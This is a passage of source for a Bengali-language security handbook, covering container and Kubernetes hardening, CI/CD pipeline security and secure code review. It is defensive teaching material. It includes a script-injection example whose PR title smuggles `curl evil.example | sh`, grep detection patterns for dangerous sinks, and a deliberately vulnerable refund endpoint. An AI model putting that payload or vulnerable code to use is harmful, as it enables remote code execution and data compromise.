  ['<code>latest</code>', 'কাল অন্য জিনিস আসবে', 'নির্দিষ্ট version, আরও ভালো digest'],
  ['<code>COPY . </code>', '<code>.git</code>, <code>.env</code>-ও ঢুকে যায়', '<code>.dockerignore</code>, শুধু দরকারি folder'],
  ['<code>ENV DB_PASSWORD</code>', 'Image যার হাতে, secret তার', 'চলার সময় secret mount'],
  ['<code>pip install</code> hash ছাড়া', 'Library বদলে দিলে টের পাবেন না', '<code>--require-hashes</code>'],
  ['<code>EXPOSE 22</code>', 'Container-এ SSH লাগে না', '<code>docker exec</code> বা debug container'],
  ['<code>USER</code> নেই', 'Root হিসেবে চলে', 'আলাদা UID']
])}
${code('dockerfile: labs/configs/Dockerfile.good', R`
FROM python:3.13-slim AS build
WORKDIR /app
COPY requirements.txt .
RUN pip install --no-cache-dir --require-hashes --prefix=/install -r requirements.txt

FROM python:3.13-slim
RUN useradd --system --uid 10001 app
COPY --from=build /install /usr/local
COPY --chown=root:root app/ /app/
USER 10001
EXPOSE 8000
CMD ["python", "/app/app.py"]`)}
<p>দুই ধাপের build: compiler আর আবর্জনা প্রথম ধাপে থেকে যায়, শেষ image ছোট। ছোট image মানে কম CVE আর attacker-এর কম হাতিয়ার। আর app-এর file root-এর, তাই app দখল হলেও নিজের code বদলাতে পারে না।</p>
<h2>চালানোর সময়ের তালা</h2>
${code('yaml: labs/configs/compose.secure.yml', R`
services:
  web:
    read_only: true                          # file system লেখা যায় না
    tmpfs: [/tmp]
    cap_drop: [ALL]                          # kernel-এর বিশেষ ক্ষমতা নেই
    security_opt: ["no-new-privileges:true"]
    mem_limit: 256m
    pids_limit: 100                          # fork bomb ঠেকায়
    ports: ["127.0.0.1:8000:8000"]           # শুধু নিজের যন্ত্র থেকে`)}
${tbl(['দেখলে থামুন', 'কেন'], [
  ['<code>--privileged</code>', 'প্রায় host-এর root'],
  ['<code>-v /var/run/docker.sock:…</code>', 'এই socket যার হাতে, host তার'],
  ['<code>-v /:/host</code>', 'পুরো disk'],
  ['<code>--network host</code>, <code>--pid host</code>', 'দেয়াল তুলে দেওয়া'],
  ['<code>docker</code> group-এ সাধারণ user', 'কার্যত root']
])}
<h2>Kubernetes: কে কী</h2>
${graph({ h: 250, nodes: { u: [80, 60, 'আপনি\nkubectl', 'neu', 'round'], api: [280, 60, 'API server', 'warn'], e: [500, 60, 'etcd\nসব secret', 'bad'], n: [280, 190, 'Node\nkubelet', 'info'], p1: [480, 190, 'Pod: web', 'info'], p2: [635, 190, 'Pod: db', 'warn'] }, edges: [['u', 'api', 'RBAC'], ['api', 'e', ''], ['api', 'n', ''], ['n', 'p1', ''], ['p1', 'p2', 'খোলা!', 'bad']], cap: 'Default-এ যেকোনো pod যেকোনো pod-এর সাথে কথা বলতে পারে' })}
<h2>৫টা বড় ঝুঁকি আর সমাধান</h2>
${tbl(['ঝুঁকি', 'সমাধান'], [
  ['সবার <code>cluster-admin</code>', 'Namespace-ভিত্তিক ছোট Role; <code>kubectl auth can-i --list --as=…</code> দিয়ে দেখা'],
  ['Pod-থেকে-pod সব খোলা', 'Default-deny NetworkPolicy, তারপর দরকারিটা খোলা'],
  ['Privileged pod', 'Pod Security Admission: <code>restricted</code>'],
  ['Secret শুধু Base64', 'etcd encryption (KMS), বা external secret manager'],
  ['Service account token সব pod-এ', '<code>automountServiceAccountToken: false</code>']
])}
${code('yaml: labs/configs/k8s-secure-pod.yaml (অংশ)', R`
spec:
  automountServiceAccountToken: false
  securityContext:
    runAsNonRoot: true
    runAsUser: 10001
    seccompProfile: {type: RuntimeDefault}
  containers:
    - name: web
      image: registry.example/web:1.4.2
      securityContext:
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        capabilities: {drop: [ALL]}
---
kind: NetworkPolicy
spec:
  podSelector: {}                  # এই namespace-এর সব pod
  policyTypes: [Ingress, Egress]   # কোনো rule নেই = সব বন্ধ`)}
<p>Egress বন্ধ করলে DNS-ও বন্ধ হয়; <code>kube-system</code>-এর port 53 আলাদা করে খুলতে হবে। আর NetworkPolicy কাজ করে শুধু যদি CNI (যেমন Calico, Cilium) সেটা মানে।</p>
<h2>চলমান container-এ কী দেখবেন</h2>
<ul><li>Container-এর ভেতরে shell চালু হওয়া। Web app-এর shell লাগে না।</li><li>চলার পরে নতুন program নামানো ও চালানো।</li><li>Service account token পড়া বা API server-এ অচেনা ডাক।</li><li><code>169.254.169.254</code>-এ যাওয়া (cloud-এর চাবি)।</li></ul>
<p>এর জন্য <b>Falco</b> বা <b>Tetragon</b> (open source), সাথে Kubernetes audit log। আক্রান্ত container সারাবেন না: প্রমাণ নিন, মুছুন, ঠিক করা image থেকে নতুন চালান।</p>
${lab('ছিদ্র গুনে কমান', `${code('bash', R`
docker build -f Dockerfile.bad  -t app:bad  .       # ছোট একটা নিজের app দিয়ে
docker build -f Dockerfile.good -t app:good .
trivy image --severity HIGH,CRITICAL app:bad  | tail -5
trivy image --severity HIGH,CRITICAL app:good | tail -5
docker run --rm app:bad  id                          # uid=0(root)
docker run --rm app:good id                          # uid=10001`)}<ol><li>দুটোর আকার (<code>docker images</code>) আর CVE-র সংখ্যা table-এ লিখুন।</li><li><code>docker history app:bad</code> চালিয়ে password খুঁজে বের করুন।</li><li><code>kind</code> দিয়ে laptop-এ ছোট cluster, তাতে <code>k8s-secure-pod.yaml</code>। <code>privileged: true</code> দিলে <code>restricted</code> namespace কী বলে?</li></ol>`)}
${oops([
  ['Container মানেই নিরাপদ ভাবা', 'Kernel এক', 'অবিশ্বস্ত code-এ আলাদা VM বা gVisor/Kata'],
  ['একবার scan করে ভুলে যাওয়া', 'কাল নতুন CVE', 'Registry-তে রোজ scan, মাসে অন্তত একবার rebuild'],
  ['<code>docker -p 5432:5432</code>', 'Docker নিজে firewall rule বসায়, ufw এড়িয়ে যেতে পারে', '<code>127.0.0.1:</code> দিন']
])}`,
sum: ['Container kernel ভাগ করে; VM-এর মতো দেয়াল নয়।', 'ছোট image, non-root, read-only, capability ছাড়া।', 'docker.sock বা --privileged মানে host দিয়ে দেওয়া।', 'Kubernetes-এ default-এ সব খোলা: RBAC, NetworkPolicy, Pod Security লাগে।'],
quiz: [
  { q: 'Container-এ <code>/var/run/docker.sock</code> mount করলে কী হয়?', o: ['দ্রুত চলে', 'ভেতর থেকে host দখল সম্ভব', 'শুধু log পড়া যায়', 'কিছু না'], a: 1, why: 'Socket দিয়ে নতুন privileged container চালিয়ে host-এর disk পাওয়া যায়।' },
  { q: 'Kubernetes Secret default-এ কেমন?', o: ['AES দিয়ে encrypted', 'Base64, encrypted নয়', 'Hash করা', 'HSM-এ'], a: 1, why: 'Base64 তালা নয়। etcd-তে encryption at rest আলাদা করে চালু করতে হয়।' },
  { q: 'আক্রান্ত container পেলে?', o: ['ভেতরে ঢুকে patch', 'প্রমাণ নিয়ে মুছে ঠিক করা image থেকে নতুন', 'Restart করলেই হবে', 'Host বন্ধ'], a: 1, why: 'Container অস্থায়ী। সমস্যা image বা config-এ; সেটা ঠিক না করলে আবার হবে।' }],
iv: [
  ['Container আর VM-এর security পার্থক্য?', 'VM-এ আলাদা kernel, hypervisor দেয়াল। Container namespace/cgroup দিয়ে আলাদা, kernel এক; তাই kernel exploit বা ভুল config-এ escape সম্ভব।'],
  ['একটা Dockerfile review-এ কী দেখবেন?', 'Base image-এর উৎস ও version, secret, USER, COPY-র পরিধি, dependency pin, multi-stage, অদরকারি package, আর scan ফল।'],
  ['Kubernetes cluster কীভাবে শক্ত করবেন?', 'API private ও SSO, ছোট RBAC, Pod Security restricted, default-deny network, secret encryption, signed image ও admission policy, audit log, node patch, runtime detection।'],
  ['Container escape কীভাবে হয়?', 'Privileged mode, host mount, docker.sock, বাড়তি capability, বা kernel/runtime-এর দুর্বলতা। বেশির ভাগই config-এর ভুল, তাই admission policy দিয়ে ঠেকানো যায়।'],
  ['Image-এ ২০০ CVE। সব ঠিক করবেন?', 'আগে base image update/ছোট করা (অনেকগুলো একবারে যায়), তারপর exploitable ও reachable, KEV/EPSS; বাকিগুলো নিয়মিত rebuild-এ; fix নেই এমনগুলো মেয়াদসহ ব্যতিক্রম।']
]});

HB.ch({ id: 'cicd', part: 7, title: 'CI/CD ও DevSecOps', en: 'Pipeline Security',
goals: ['Pipeline কেন দামি লক্ষ্য বুঝতে', 'Secret, code, dependency scan বসাতে', 'GitHub Actions-এর চেনা ভুল ধরতে', 'Developer-দের বিরক্ত না করে security যোগ করতে'],
body: `
<p>Developer code লিখে push করেন; কয়েক মিনিটে সেটা নিজে নিজে test হয়ে production-এ যায়। এই যন্ত্রের নাম <b>CI/CD pipeline</b>। এর হাতে production-এর চাবি আছে। তাই attacker ভাবে: server ভাঙব কেন, <b>যে যন্ত্র server-এ লেখে সেটাই ভাঙি।</b></p>
${ex('পানির ট্যাংক', 'একটা বিল্ডিং-এর ৪০টা ফ্ল্যাটে আলাদা করে বিষ না দিয়ে ছাদের ট্যাংকে দিলেই হয়। Supply chain attack ঠিক এটাই।')}
<h2>কোন ধাপে কোন পরীক্ষা</h2>
${flow([['Laptop', 'Pre-commit: secret scan', 'good'], ['Pull request', 'SAST, SCA, IaC, review', 'good'], ['Build', 'SBOM, image scan, সই', 'info'], ['Staging', 'DAST', 'info'], ['Deploy', 'সই যাচাই, OIDC', 'warn'], ['Production', 'নজরদারি', 'warn']])}
${tbl(['পরীক্ষা', 'খোঁজে', 'Open source tool', 'সীমা'], [
  ['Secret scan', 'Code-এ key, password', 'Gitleaks, TruffleHog', 'নতুন ধরনের token বাদ যেতে পারে'],
  ['SAST', 'নিজের code-এর ভুল', 'Semgrep, CodeQL', 'False positive; business logic দেখে না'],
  ['SCA', 'Library-র CVE', 'Trivy, OSV-Scanner, Dependabot', 'ব্যবহার হয় কি না সবসময় জানে না'],
  ['IaC scan', 'Terraform, YAML-এর ভুল', 'Trivy, Checkov', 'চলমান অবস্থা দেখে না'],
  ['DAST', 'চলমান app-এর ছিদ্র', 'OWASP ZAP', 'Login-এর পেছনে যাওয়া কঠিন']
])}
<h2>একটা কাজের pipeline</h2>
${code('yaml: labs/configs/security-pipeline.yml', R`
name: security
on:
  pull_request:
  push: { branches: [main] }
permissions:
  contents: read                     # token শুধু পড়তে পারে
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      # Tag সরানো যায়, SHA বা digest যায় না। হালনাগাদ করুক Renovate বা Dependabot
      - uses: actions/checkout@d23441a48e516b6c34aea4fa41551a30e30af803  # v6.1.0
        with: { fetch-depth: 0, persist-credentials: false }
      - name: Secret scan
        run: docker run --rm -v "$PWD:/repo" ghcr.io/gitleaks/gitleaks:v8.30.1@sha256:c00b6bd0aeb3071cbcb79009cb16a60dd9e0a7c60e2be9ab65d25e6bc8abbb7f git /repo --redact
      - name: Code scan (SAST)
        run: |
          pipx run semgrep scan --config p/default --error .
      - name: Dependency and config scan
        run: docker run --rm -v "$PWD:/repo" aquasec/trivy:0.77.0@sha256:6c905f47039ccead7e05e9c452b9a880e02d5a410d7eb6b70fa71fd9f7f54a36 fs --scanners vuln,misconfig --severity HIGH,CRITICAL --exit-code 1 /repo`)}
<h2>GitHub Actions-এর তিনটা বিখ্যাত ভুল</h2>
<h3>১. Script injection</h3>
${code('yaml', `
# ভাঙা: PR-এর শিরোনাম যে কেউ লিখতে পারে:  a"; curl evil.example | sh; "
- run: |
    echo "Title: $` + `{{ github.event.pull_request.title }}"

# ঠিক: environment দিয়ে, উদ্ধৃতি চিহ্নের ভেতরে
- env:
    TITLE: $` + `{{ github.event.pull_request.title }}
  run: |
    echo "Title: $TITLE"`)}
<h3>২. Tag বদলে যায়</h3>
${code('yaml', R`
- uses: someone/cool-action@v3                                        # v3 কাল অন্য code হতে পারে
- uses: someone/cool-action@1f0c8a2e4b6d8f0a1c3e5a7b9d1f3e5a7c9b1d3f  # v3.1.4, বদলায় না`)}
<p>২০২৫ সালের মার্চে জনপ্রিয় <code>tj-actions/changed-files</code> action-এ ঠিক এটাই ঘটে: attacker পুরনো tag-গুলোকে খারাপ code-এর দিকে ঘুরিয়ে দেয়, আর যেসব repo tag ব্যবহার করত তাদের secret build log-এ ছাপা হয়ে যায়। যারা আগের ভালো SHA-তে pin করেছিল তারা বেঁচে যায়।</p>
<h3>৩. <code>pull_request_target</code></h3>
<p>এটা অচেনা মানুষের PR-এও repo-র secret দেয়। এর সাথে সেই PR-এর code checkout করে চালালে attacker-কে চাবি দিয়ে দেওয়া হলো। সাধারণ <code>pull_request</code> ব্যবহার করুন।</p>
<h2>Secret ফাঁস হলে: ক্রমটা জরুরি</h2>
<ol><li><b>আগে বাতিল ও নতুন key।</b> মিনিটের ব্যাপার; bot সারাদিন GitHub খোঁজে।</li><li>সেই key দিয়ে কী হয়েছে, log দেখা।</li><li>তারপর ইচ্ছে হলে history থেকে মোছা। <b>মুছলেই নিরাপদ নয়</b>: fork, cache, কারও clone-এ থেকে যায়।</li><li>Push protection চালু, যাতে আবার না হয়।</li></ol>
<h2>Dependency: অন্যের code, আপনার ঝুঁকি</h2>
${tbl(['আক্রমণ', 'কীভাবে', 'ঠেকানো'], [
  ['Typosquatting', '<code>reqeusts</code>', 'Lockfile, নতুন dependency review'],
  ['Dependency confusion', 'আপনার ভেতরের package-এর নামে public-এ বড় version', 'Scope, registry নির্দিষ্ট করা'],
  ['Maintainer-এর account চুরি', 'চেনা package-এর নতুন version-এ malware', 'কয়েক দিন পুরনো না হলে update নয়; hash pin'],
  ['Install script', '<code>npm install</code>-এই code চলে', '<code>--ignore-scripts</code>, আলাদা build যন্ত্র']
])}
<p><b>SBOM</b> হলো উপাদানের তালিকা, খাবারের প্যাকেটের মতো: <code>syft . -o cyclonedx-json > sbom.json</code>। পরের Log4Shell-এর দিন “আমরা কি আক্রান্ত?” প্রশ্নের উত্তর তিন সপ্তাহে নয়, তিন মিনিটে।</p>
<p><b>SLSA</b> আর <b>Sigstore (cosign)</b> প্রমাণ করে: এই image আমাদের pipeline-ই বানিয়েছে, এই commit থেকে, মাঝে কেউ বদলায়নি।</p>
<h2>Developer-এর বন্ধু হওয়া</h2>
<ol><li>প্রথম মাস শুধু দেখান, আটকাবেন না।</li><li>তারপর আটকান শুধু <b>নতুন</b> ও <b>নিশ্চিত</b> High। পুরনো ৪০০টা আলাদা পরিকল্পনায়।</li><li>প্রতিটা finding-এ: কেন, কীভাবে ঠিক, উদাহরণ।</li><li>Scan ১০ মিনিটের কম।</li><li>False positive বন্ধ করার সহজ উপায়, কারণ লিখে।</li></ol>
${lab('নিজের repo-তে pipeline', `<ol><li>নিজের একটা repo-তে <code>security-pipeline.yml</code> রাখুন <code>.github/workflows/security.yml</code> নামে।</li><li>একটা branch-এ ইচ্ছে করে দুটো ভুল দিন: <code>sqli_demo.py</code>-এর <code>find_bad</code>, আর পুরনো version-এর একটা library। PR খুলুন।</li><li>কোনটা ধরল, কোনটা ধরল না? কত মিনিট লাগল?</li><li>ঠিক করে সবুজ করুন। Branch protection-এ এই check বাধ্যতামূলক করুন।</li><li>লাল আর সবুজ PR-এর ছবি: portfolio-র চমৎকার প্রমাণ।</li></ol><p>আসল secret দিয়ে পরীক্ষা করবেন না; gitleaks-এর documentation-এর নকল নমুনা নিন।</p>`)}
${oops([
  ['একদিনে ৫টা scanner, সব block', 'সবাই bypass শেখে', 'একটা একটা করে'],
  ['Self-hosted runner public repo-তে', 'অচেনা PR আপনার network-এ code চালায়', 'অস্থায়ী runner, public-এ নয়'],
  ['একজনই লিখে নিজেই merge', 'একটা account চুরি = production', 'Branch protection, দ্বিতীয় জনের review']
])}`,
sum: ['Pipeline-এর হাতে production-এর চাবি, তাই সেটাও production।', 'Secret ফাঁস: আগে বদল, পরে মোছা।', 'Action ও image SHA দিয়ে pin, token read-only।', 'আগে দেখান, পরে আটকান; শুধু নতুন ও নিশ্চিতটা।'],
quiz: [
  { q: 'AWS key ভুল করে public repo-তে push হলো। প্রথম কাজ?', o: ['Commit মোছা', 'Repo private করা', 'Key বাতিল করা', 'কাউকে না বলা'], a: 2, why: 'Key হয়তো ইতিমধ্যে কপি হয়েছে। বাতিল না করা পর্যন্ত বাকি সব কাজ সাজসজ্জা।' },
  { q: 'Third-party action কীভাবে ব্যবহার নিরাপদ?', o: ['@main', '@v3', 'পুরো commit SHA', 'যেকোনোটা'], a: 2, why: 'Branch ও tag সরানো যায়, SHA বদলায় না।' },
  { q: 'SBOM কেন দরকার?', o: ['App দ্রুত করতে', 'কোন app-এ কোন library আছে দ্রুত জানতে', 'Code লুকাতে', 'License কিনতে'], a: 1, why: 'নতুন CVE এলে সাথে সাথে বোঝা যায় কোথায় কোথায় আক্রান্ত।' }],
iv: [
  ['একটা CI/CD pipeline কীভাবে সুরক্ষিত করবেন?', 'Branch protection ও review, least-privilege token, OIDC, action/image pin, আলাদা অস্থায়ী runner, secret scanning, SAST/SCA, সই ও provenance, আর pipeline-এর log-এ নজর।'],
  ['Shift left মানে কী? সীমা কী?', 'ভুল যত আগে ধরা যায় তত সস্তা। কিন্তু সব finding developer-এর ঘাড়ে চাপালে উল্টো হয়; ভালো default, কম noise আর চলমান নজরদারিও লাগে।'],
  ['SAST আর DAST-এর পার্থক্য?', 'SAST code পড়ে, দ্রুত, লাইন নম্বর দেয়, false positive বেশি। DAST চলমান app-এ বাইরে থেকে, আসল আচরণ দেখে, কিন্তু কোড কোথায় জানে না ও সব পথ পায় না।'],
  ['একটা supply chain attack-এর উদাহরণ দিন।', '২০২৫-এর tj-actions/changed-files: tag ঘুরিয়ে খারাপ code, secret log-এ। শিক্ষা: SHA pin, কম অনুমতির token, log ও secret rotation।'],
  ['Developer-রা scanner বন্ধ করে দিতে চায়। কী করবেন?', 'তাদের কষ্টের data দেখা (false positive, সময়), rule কমানো, শুধু নতুন High block, ঠিক করার উদাহরণ, আর একসাথে সীমা ঠিক করা।']
]});

HB.ch({ id: 'code-review', part: 7, title: 'Secure Code Review', en: 'Secure Code Review',
goals: ['অচেনা code-এ কোথা থেকে শুরু করবেন জানতে', 'Source থেকে sink পর্যন্ত data অনুসরণ করতে', '৮টা চেনা ভুল চোখে ধরতে', 'এমন comment লিখতে যা developer পছন্দ করে'],
body: `
<p>Scanner বলে “৪২ নম্বর লাইনে সমস্যা থাকতে পারে।” মানুষ বলে “এই app-এ যে কেউ অন্যের order বাতিল করতে পারে।” দ্বিতীয়টা scanner প্রায় পারে না। এজন্য code review শেখা।</p>
<h2>সব পড়বেন না, পথ ধরুন</h2>
${flow([['<b>Source</b>', 'বাইরের লেখা কোথায় ঢোকে: request, file, queue', 'bad'], ['পথ', 'মাঝে কেউ যাচাই করে? কী দিয়ে?', 'warn'], ['<b>Sink</b>', 'বিপজ্জনক জায়গা: SQL, shell, HTML, file path, URL', 'bad']], { cap: 'যাচাই ছাড়া source থেকে sink-এ পৌঁছালেই দুর্বলতা' })}
${code('bash: sink খোঁজা', R`
grep -rnE "execute\(f|execute\(.*%|\.format\(" --include=*.py .     # SQL জোড়া
grep -rnE "os\.system|shell=True|eval\(|pickle\.loads|yaml\.load\(" --include=*.py .
grep -rnE "innerHTML|dangerouslySetInnerHTML|document\.write" --include=*.js --include=*.tsx .
grep -rnE "verify=False|rejectUnauthorized: *false|InsecureSkipVerify" .`)}
<h2>পরীক্ষা: এই code-এ কয়টা ভুল?</h2>
${code('python', R`
 1  @app.post("/api/orders/<int:order_id>/refund")
 2  def refund(order_id):
 3      user = get_user(request.headers["X-User-Id"])
 4      order = db.execute(f"SELECT * FROM orders WHERE id = {order_id}").fetchone()
 5      amount = float(request.json["amount"])
 6      if order.status != "refunded":
 7          payment.refund(order.payment_id, amount)
 8          db.execute("UPDATE orders SET status='refunded' WHERE id = ?", (order_id,))
 9      log.info(f"refund {request.json}")
10      return {"ok": True, "card": order.card_number}`)}
<p>কাগজ নিন, ৫ মিনিট খুঁজুন, তারপর খুলুন।</p>
<details class="iv"><summary>উত্তর: ৮টা</summary><div><ol>
<li><b>লাইন ৩: নকল পরিচয়।</b> Header যে কেউ লিখতে পারে। Session বা যাচাই করা token থেকে নিন।</li>
<li><b>অনুপস্থিত: authorization।</b> order-টা এই user-এর কি না, refund করার অধিকার আছে কি না, কোথাও দেখা হয়নি। <b>সবচেয়ে বড় ভুল, আর এটা একটা লাইন নয়, একটা না-থাকা লাইন।</b></li>
<li><b>লাইন ৪: SQL জোড়া।</b> <code>int:</code> আছে বলে এখন চলছে, কিন্তু অভ্যাসটা খারাপ; কাল কেউ route বদলালেই ছিদ্র।</li>
<li><b>লাইন ৫: amount বিশ্বাস করা।</b> ১০০ টাকার order-এ ১ লাখ refund। সর্বোচ্চ সীমা নেই; ঋণাত্মক বা <code>NaN</code>-ও চলে। টাকায় <code>float</code>-ও ভুল, <code>Decimal</code> নিন।</li>
<li><b>লাইন ৬-৮: race condition।</b> একসাথে ১০টা request পাঠালে সবাই “refunded নয়” দেখে, ১০ বার টাকা যায়।</li>
<li><b>লাইন ৪, ৬: order না থাকলে</b> <code>None</code>, 500 error।</li>
<li><b>লাইন ৯: পুরো request log-এ</b>, গোপন তথ্যসহ।</li>
<li><b>লাইন ১০: card নম্বর ফেরত।</b> দরকার নেই, আর পুরোটা জমা রাখাই উচিত নয়।</li></ol></div></details>
${code('python: সারানো', R`
@app.post("/api/orders/<int:order_id>/refund")
@require_role("support")                                            # কে করতে পারে
def refund(order_id):
    amount = parse_money(request.json.get("amount"))                # Decimal, > 0
    with db.transaction():
        order = db.execute(
            "SELECT * FROM orders WHERE id = ? AND shop_id = ? FOR UPDATE",   # তালা
            (order_id, current_user.shop_id)).fetchone()
        if order is None:
            abort(404)
        if order.status != "paid" or amount > order.total:
            abort(409)
        db.execute("UPDATE orders SET status='refund_pending' WHERE id = ?", (order_id,))
    payment.refund(order.payment_id, amount, idempotency_key=f"refund-{order_id}")   # দুবার নয়
    audit.write(actor=current_user.id, action="refund", order=order_id, amount=str(amount))
    return {"ok": True}`)}
<p>Payment-এর ডাকটা transaction-এর বাইরে, কারণ বাইরের সেবা ধীর হলে database-এ তালা ঝুলে থাকবে। মাঝপথে মরলে <code>refund_pending</code> দেখে একটা কাজ আবার চেষ্টা করবে; idempotency key থাকায় টাকা একবারই যাবে।</p>
<h2>৮টা প্রশ্ন, প্রতিটা PR-এ</h2>
<ol><li>নতুন endpoint? <b>Authentication আর object-level authorization</b> কোথায়?</li><li>বাইরের লেখা কোন sink-এ যাচ্ছে?</li><li>টাকা, পরিমাণ, role, মালিকের id কি client থেকে আসছে?</li><li>একসাথে দুবার এলে?</li><li>ব্যর্থ হলে খোলা থাকে, না বন্ধ? (<code>except: return True</code>!)</li><li>Response বা log-এ বাড়তি কী যাচ্ছে?</li><li>নতুন dependency বা বাইরের URL?</li><li>Test আছে, <b>যে পারা উচিত নয় তার জন্যও</b>?</li></ol>
<h2>ভাষা ধরে চেনা ফাঁদ</h2>
${tbl(['ভাষা', 'খুঁজুন'], [
  ['Python', '<code>pickle.loads</code>, <code>yaml.load</code>, <code>subprocess(shell=True)</code>, <code>debug=True</code>, <code>render_template_string</code>'],
  ['JavaScript / TypeScript', '<code>innerHTML</code>, <code>eval</code>, prototype pollution, <code>child_process.exec</code>, regex-এ ReDoS'],
  ['Java', '<code>ObjectInputStream</code>, XXE, string জোড়া JPQL, <code>@PreAuthorize</code> নেই'],
  ['PHP', '<code>include($_GET…)</code>, <code>unserialize</code>, <code>==</code> দিয়ে hash তুলনা'],
  ['Go', 'ভুল (error) ফেলে দেওয়া, <code>text/template</code> দিয়ে HTML, <code>InsecureSkipVerify</code>'],
  ['C / C++', '<code>strcpy</code>, <code>sprintf</code>, সীমার হিসাব, use-after-free']
])}
<h2>এমন comment যা কাজ করে</h2>
${tbl(['❌', '✅'], [
  ['“এটা insecure।”', '“এখানে <code>order_id</code> বদলে অন্য দোকানের order refund করা যায়: login করে <code>/orders/1041/refund</code>। Query-তে <code>shop_id</code> মেলালে হবে (উদাহরণ দিলাম)। একটা cross-shop test যোগ করলে ভবিষ্যতেও ধরা পড়বে।”'],
  ['“Authorization জানেন না?”', '“আমাদের <code>require_role</code> helper আছে, <code>invoices.py:31</code>-এ ব্যবহার দেখুন।”']
])}
<p>সূত্র: <b>কী হতে পারে → কীভাবে দেখা যায় → কীভাবে ঠিক হয়।</b> আর জরুরি না হলে বলে দিন “nit” বা “পরে করলেও চলবে”।</p>
<h2>একই ভুল আবার না হওয়ার ব্যবস্থা</h2>
<p>একই ভুল তিনবার পেলে তিনটা comment নয়, একটা <b>Semgrep rule</b>:</p>
${code('yaml', R`
rules:
  - id: sql-fstring
    languages: [python]
    severity: ERROR
    message: SQL-এ f-string নয়; ? দিয়ে parameter পাঠান।
    patterns:
      - pattern-either:
          - pattern: $DB.execute(f"...", ...)
          - pattern: $DB.execute("..." + $X, ...)`)}
<p>আরও ভালো: এমন helper বানানো যেটা দিয়ে ভুল করাই যায় না।</p>
${lab('আসল code review', `<ol><li><code>labs/sqli_demo.py</code>-তে ওপরের Semgrep rule চালান: <code>semgrep --config rule.yml sqli_demo.py</code>। <code>find_bad</code>-এ SQL আগে variable-এ রাখা। ধরল? না ধরলে কেন, কীভাবে rule ঠিক করবেন?</li><li>OWASP Juice Shop-এর source-এ <code>routes/login.ts</code> খুলে SQL injection খুঁজুন, ঠিক করা version লিখুন।</li><li>একটা open source project-এর পুরনো security fix-এর commit পড়ুন (GitHub Advisory থেকে)। ভুলটা কী ছিল, কেন review-এ ধরা পড়েনি?</li><li>তিনটার একটা নিয়ে ওপরের সূত্রে review comment লিখুন।</li></ol>`)}
${oops([
  ['শুধু বদলানো লাইন দেখা', 'না-থাকা যাচাই চোখে পড়ে না', 'পুরো endpoint-এর পথ দেখুন'],
  ['Scanner সবুজ = নিরাপদ', 'IDOR, race, logic বাদ', '৮টা প্রশ্ন মানুষ করবে'],
  ['৪০টা খুঁতখুঁতে comment', 'আসলটা হারিয়ে যায়', 'সবচেয়ে বড় ৩টা আগে']
])}`,
sum: ['Source থেকে sink পর্যন্ত পথ ধরুন।', 'সবচেয়ে বড় ভুল প্রায়ই একটা না-থাকা লাইন: authorization।', 'টাকা আর পরিচয় কখনো client থেকে বিশ্বাস নয়।', 'Comment: কী হতে পারে, কীভাবে দেখা যায়, কীভাবে ঠিক হয়।'],
quiz: [
  { q: 'Scanner কোনটা ধরতে সবচেয়ে দুর্বল?', o: ['SQL f-string', 'অন্যের order দেখা (IDOR)', 'hard-coded password', 'পুরনো library'], a: 1, why: 'কোন order কার, সেটা ব্যবসার নিয়ম। Scanner সেটা জানে না।' },
  { q: '<code>try: check() except: return True</code>-এর সমস্যা?', o: ['ধীর', 'ভুল হলে অনুমতি দিয়ে দেয় (fail open)', 'Python 2', 'কিছু না'], a: 1, why: 'Security যাচাই ব্যর্থ হলে দরজা বন্ধ থাকা উচিত (fail closed)।' },
  { q: 'একসাথে দুবার refund ঠেকায় কোনটা?', o: ['HTTPS', 'বড় password', 'Row lock / atomic update + idempotency key', 'CAPTCHA'], a: 2, why: 'যাচাই আর বদল একসাথে না হলে মাঝের ফাঁকে দ্বিতীয় request ঢুকে পড়ে।' }],
iv: [
  ['অচেনা codebase review কীভাবে শুরু করবেন?', 'App কী করে, দামি data ও role; entry point-এর তালিকা; authentication/authorization কোথায় হয়; তারপর source → sink; scanner-এর ফল সহায়ক হিসেবে।'],
  ['(Code দেখিয়ে) সমস্যা কী?', 'জোরে ভাবুন: input কোথায়, কে বিশ্বাস করছে, কোথায় যাচ্ছে, কী <b>নেই</b>। প্রথমে authorization, তারপর injection, race, error, log। সবচেয়ে বড়টা আগে বলুন, সমাধানসহ।'],
  ['Input validation আর output encoding-এর পার্থক্য?', 'Validation ঢোকার সময় আকার-ধরন ঠিক কি না; encoding বেরোনোর সময় গন্তব্যের ভাষা অনুযায়ী। XSS-এর মূল সমাধান encoding, SQLi-র parameterization।'],
  ['Race condition কীভাবে খুঁজবেন ও ঠিক করবেন?', '“আগে দেখো, পরে করো” ধরন খোঁজা; একসাথে অনেক request দিয়ে test; atomic update, row lock, unique constraint, idempotency key।'],
  ['Developer আপনার finding মানছে না।', 'একটা কাজ করা উদাহরণ দেখানো, প্রভাব ব্যবসার ভাষায়, সমাধানে সাহায্য; তবু মতভেদ হলে ঝুঁকির মালিকের সিদ্ধান্ত, লিখিত। নিজের ভুল হলে সাথে সাথে মানা।']
]});
})();
